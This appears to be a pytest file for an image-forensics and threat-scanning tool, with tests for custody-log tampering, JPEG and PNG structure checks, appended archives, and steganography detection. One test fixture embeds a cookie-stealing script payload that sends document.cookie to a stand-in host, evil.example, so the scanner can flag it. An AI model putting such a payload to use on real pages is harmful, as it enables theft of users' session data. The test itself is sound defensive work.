import io
import json
import struct
import zlib

import numpy as np
from PIL import Image, PngImagePlugin

from conftest import jpeg_bytes, photo_like, png_bytes
from vortex import jpegparse
from vortex.custody import CustodyLog
from vortex.threats import scan, stego


def test_custody_chain_detects_tampering(tmp_path):
    log = CustodyLog(tmp_path / "c.jsonl")
    log.append("received", sha256="a" * 64)
    log.append("analysed", report_sha256="b" * 64)
    assert log.verify()["valid"]
    lines = (tmp_path / "c.jsonl").read_text().splitlines()
    e = json.loads(lines[0])
    e["sha256"] = "c" * 64
    lines[0] = json.dumps(e, sort_keys=True)
    (tmp_path / "c.jsonl").write_text("\n".join(lines) + "\n")
    assert not log.verify()["valid"]


def test_jpeg_quality_estimate_and_structure(rgb):
    st = jpegparse.parse(jpeg_bytes(rgb, q=75))
    assert st.valid and st.scans == 1 and st.trailing_bytes == 0
    q = jpegparse.estimate_quality(jpegparse.zigzag_to_natural(st.dqt[0]["values"]))
    assert q["estimated_quality"] == 75 and q["standard_ijg_table"]


def test_progressive_jpeg_scans(rgb):
    st = jpegparse.parse(jpeg_bytes(rgb, q=85, progressive=True))
    assert st.sof["type"] == "progressive" and st.scans > 1


def test_clean_jpeg_has_no_threats(rgb):
    rep = scan.scan(jpeg_bytes(rgb), "photo.jpg").to_json()
    assert rep["overall"] == "clean", rep["findings"]


def test_zip_appended_after_jpeg_is_found(rgb):
    import zipfile
    zb = io.BytesIO()
    with zipfile.ZipFile(zb, "w") as z:
        z.writestr("payload.txt", "secret " * 50)
    data = jpeg_bytes(rgb) + zb.getvalue()
    rep = scan.scan(data, "photo.jpg").to_json()
    ids = {f["id"] for f in rep["findings"]}
    assert "appended_data" in ids and "embedded_file" in ids
    assert rep["highest_severity"] in ("high", "critical")


def test_script_in_png_text_chunk(rgb):
    info = PngImagePlugin.PngInfo()
    info.add_text("Comment", "<script>fetch('http://evil.example/x?c='+document.cookie)</script>")
    rep = scan.scan(png_bytes(rgb[:64, :64], info), "x.png").to_json()
    titles = " ".join(f["title"] for f in rep["findings"])
    assert "script tag" in titles and rep["highest_severity"] in ("high", "critical")


def test_extension_mismatch(rgb):
    rep = scan.scan(png_bytes(rgb[:32, :32]), "holiday.jpg").to_json()
    assert any(f["id"] == "type_mismatch" for f in rep["findings"])


def test_png_crc_error(rgb):
    data = bytearray(png_bytes(rgb[:32, :32]))
    i = data.find(b"IDAT")
    data[i + 10] ^= 0xFF
    rep = scan.scan(bytes(data), "x.png").to_json()
    assert any(f["id"] == "png_crc" for f in rep["findings"])


def test_malformed_jpeg_length(rgb):
    data = bytearray(jpeg_bytes(rgb))
    i = data.find(b"\xff\xdb")
    data[i + 2:i + 4] = struct.pack(">H", 65000)
    rep = scan.scan(bytes(data[:5000]), "x.jpg").to_json()
    assert any(f["id"] == "jpeg_structure" for f in rep["findings"])


def test_lsb_embedding_detected_and_clean_png_not_flagged():
    rgb = photo_like(400, 400, seed=3)
    clean = stego.analyse(rgb, "PNG")
    assert not clean["indicators"], clean["indicators"]
    msg = (b"PK\x03\x04" + bytes(np.random.default_rng(1).integers(0, 256, 50000, dtype=np.uint8)))
    bits = np.unpackbits(np.frombuffer(msg, np.uint8))
    flat = rgb.reshape(-1).copy()
    flat[: len(bits)] = (flat[: len(bits)] & 0xFE) | bits
    hidden = flat.reshape(rgb.shape)
    res = stego.analyse(hidden, "PNG")
    assert res["indicators"], res


def test_fuzzed_inputs_never_crash():
    rng = np.random.default_rng(0)
    base = jpeg_bytes(photo_like(128, 128))
    for k in range(60):
        b = bytearray(base)
        for _ in range(rng.integers(1, 30)):
            b[rng.integers(0, len(b))] = rng.integers(0, 256)
        if k % 3 == 0:
            b = b[: rng.integers(10, len(b))]
        scan.scan(bytes(b), "f.jpg").to_json()
        jpegparse.parse(bytes(b))
